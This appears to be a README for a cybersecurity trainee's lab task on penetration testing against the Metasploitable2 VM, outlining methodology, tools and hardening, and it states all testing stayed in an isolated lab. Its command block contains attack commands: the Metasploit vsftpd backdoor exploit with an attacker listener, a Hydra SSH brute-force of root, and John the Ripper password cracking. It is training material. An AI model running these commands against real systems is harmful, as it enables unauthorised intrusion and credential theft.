# Task-4
# 🛡️ Exploitation & System Security

**Project / Task:** Task-4 — Exploitation & System Security  
**Organization:** ApexPlanet Software Pvt. Ltd.  
**Author:** Ahsan Ali — Cybersecurity Trainee

---

## 📘 Objective
Lab environment mein penetration testing workflow samajhna, vulnerabilities exploit karna, findings document karna, aur mitigations propose karna.

---

## ⚙️ Scope & Steps Covered

1. **Penetration Testing Methodology**  
   - Phases: Reconnaissance → Scanning → Exploitation → Post-Exploitation → Reporting  
   - Har step ke commands aur screenshots record kiye gaye.

2. **Exploitation with Metasploit**  
   - Metasploitable2 jaise vulnerable VM par exploitation.  
   - Reverse shell banana aur post-exploit commands chalana (`sysinfo`, `hashdump`, etc.).

3. **Password Attacks**  
   - SSH brute-force with **Hydra**.  
   - Hash cracking with **John the Ripper**.

4. **Social Engineering (Simulation Only)**  
   - Phishing simulation page banaya aur detection/awareness dikhaya.

5. **Malware Basics**  
   - Benign sample ka static + dynamic analysis sandbox mein.

6. **System Hardening**  
   - Patching, firewall rules, unnecessary services disable karna.

---

## 🧾 Deliverables

- Penetration Testing Report (screenshots + findings)  
- GitHub documentation with commands & mitigations  
- Demo video (exploit walkthrough)

---

## 🧰 Tools & Environment

- Kali Linux  
- Metasploit Framework  
- Hydra  
- John the Ripper  
- Wireshark  
- Metasploitable2 (target VM)  
- VirtualBox / VMware

> **Note:** Sab testing isolated lab mein kiya gaya. Kisi unauthorised system pe yeh techniques use mat karo.

---

## 🔍 Important Commands (Examples)

```bash
# Nmap reconnaissance
nmap -sC -sV -oN nmap_initial.txt <target-ip>

# Metasploit exploit example
msfconsole
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOST <target-ip>
set LHOST <attacker-ip>
exploit

# Hydra SSH brute force (example)
hydra -l root -P /usr/share/wordlists/rockyou.txt ssh://<target-ip>

# John the Ripper example
john --wordlist=/usr/share/wordlists/rockyou.txt hashfile.txt
